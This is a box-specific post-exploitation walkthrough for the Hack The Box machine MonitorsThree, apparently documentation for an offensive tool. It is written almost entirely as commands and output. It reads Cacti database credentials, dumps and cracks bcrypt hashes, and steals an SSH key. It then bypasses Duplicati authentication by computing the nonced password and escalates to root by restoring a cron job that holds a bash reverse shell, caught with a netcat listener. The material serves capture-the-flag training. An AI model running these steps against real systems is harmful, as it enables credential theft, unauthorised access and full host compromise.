# MonitorsThree — post-exploitation reference (operator-run)

> Box-specific operator steps for **HTB MonitorsThree** (10.129.x / `monitorsthree.htb`), for use
> **after** Aiszxen has confirmed the SQL injection and you have a foothold (e.g. via the Cacti
> CVE-2024-25641 module in `offensive.exploit_modules`).
>
> These are **manual post-exploitation**, not Aiszxen intents: they need a live shell, offline hash
> cracking (`john`/`hashcat`), and an interactive Duplicati web session. Run them from your own
> shell, in-scope and authorised.

## Stage 1 — www-data → marcus (lateral movement)

From the www-data shell (Cacti RCE):

```bash
# 1. Read the Cacti DB credentials
cat /var/www/html/cacti/include/global.php
#   database_username = cactiuser
#   database_password = cactiuser

# 2. Dump the Cacti user_auth table (bcrypt hashes)
mysql -u cactiuser -p'cactiuser' cacti -e "SELECT username, password FROM user_auth;"
#   admin  $2y$10$tjPSsSP6UovL3OTNeam4Oe24TSRuSRRApmqf5vPinSer3mDuyG90G
#   guest  $2y$10$SO8woUvjSFMr1CDo8O3cz.S6uJoqLaTe6/mvIcUuXzKsATo77nLHu
#   marcus $2y$10$Fq8wGXvlM3Le.5LIzmM9weFs9s6W2i1FLg3yrdNGmkIaxo79IBjtK

# 3. Crack marcus's hash offline (on your box)
echo '$2y$10$Fq8wGXvlM3Le.5LIzmM9weFs9s6W2i1FLg3yrdNGmkIaxo79IBjtK' > marcus.hash
john --wordlist=/usr/share/wordlists/rockyou.txt --fork=4 marcus.hash   # -> 12345678910

# 4. Become marcus (password from the crack), then use the SSH key
su marcus                 # password: 12345678910
cat ~/.ssh/id_rsa         # copy to your box, chmod 600
# then from your box:
ssh -i key marcus@10.129.231.115        # -> user flag: /home/marcus/user.txt
```

Also available as a script: [`lateral-to-marcus.sh`](lateral-to-marcus.sh) (run it **on the target**
from the www-data shell).

## Stage 2 — marcus → root (Duplicati auth bypass)

Duplicati listens on `127.0.0.1:8200`.

```bash
# 1. Confirm + port-forward
netstat -tulnp                          # see 127.0.0.1:8200
ssh marcus@10.129.231.115 -L 8200:127.0.0.1:8200 -i key
#   browse to http://127.0.0.1:8200

# 2. Grab the Duplicati passphrase + salt from its SQLite DB
find / -name Duplicati-server.sqlite 2>/dev/null    # /opt/duplicati/config/Duplicati-server.sqlite
scp -i key marcus@10.129.231.115:/opt/duplicati/config/Duplicati-server.sqlite .
#   open it (sqlite3 / sqlitebrowser): table `Option`
#     server-passphrase        = Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho=
#     server-passphrase-salt   = xTfykWV1dATpFZvPhCIEJLJzYA5A4L74hX7FK8XmY0I=

# 3. Derive the salted passphrase (hex of the base64 passphrase)
echo 'Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho=' | base64 -d | xxd -p -c 256
#   -> 59be9ef39e4bdec37d2d3682bb03d7b9abadb304c841b7a498c02bec1acad87a

# 4. In the Duplicati login page, intercept the POST /login.cgi response to get the `Nonce`
#    (it returns {"Status":"OK","Nonce":"...","Salt":"..."}).

# 5. In the browser console (the page loads CryptoJS), compute the nonced password:
#      var saltedpwd = '59be9ef39e4bdec37d2d3682bb03d7b9abadb304c841b7a498c02bec1acad87a';
#      var noncedpwd = CryptoJS.SHA256(
#          CryptoJS.enc.Hex.parse(CryptoJS.enc.Base64.parse('<NONCE>') + saltedpwd)
#      ).toString(CryptoJS.enc.Base64);
#      console.log(noncedpwd);
#    (Substitute the actual Nonce from step 4.)

# 6. Forward the login POST, replace the `password` parameter with the URL-encoded noncedpwd.
#    You are now authenticated to Duplicati.

# 7. Plant a root cron and restore it into /etc/cron.d
echo '* * * * * root /bin/bash -c "bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1"' > /home/marcus/rce
#    In Duplicati: add a backup (name rce, "No encryption", destination = local folder, source
#    data = /source/home, Run now), then Restore -> select `rce` -> restore to /source/etc/cron.d.

# 8. netcat listener -> root
nc -lnvp <LPORT>
#   -> root shell; flag: /root/root.txt
```

> The Duplicati crypto step is interactive (browser + CryptoJS + Burp), so it is documented rather
> than scripted. Its `server-passphrase`/`salt` values are specific to this box instance.
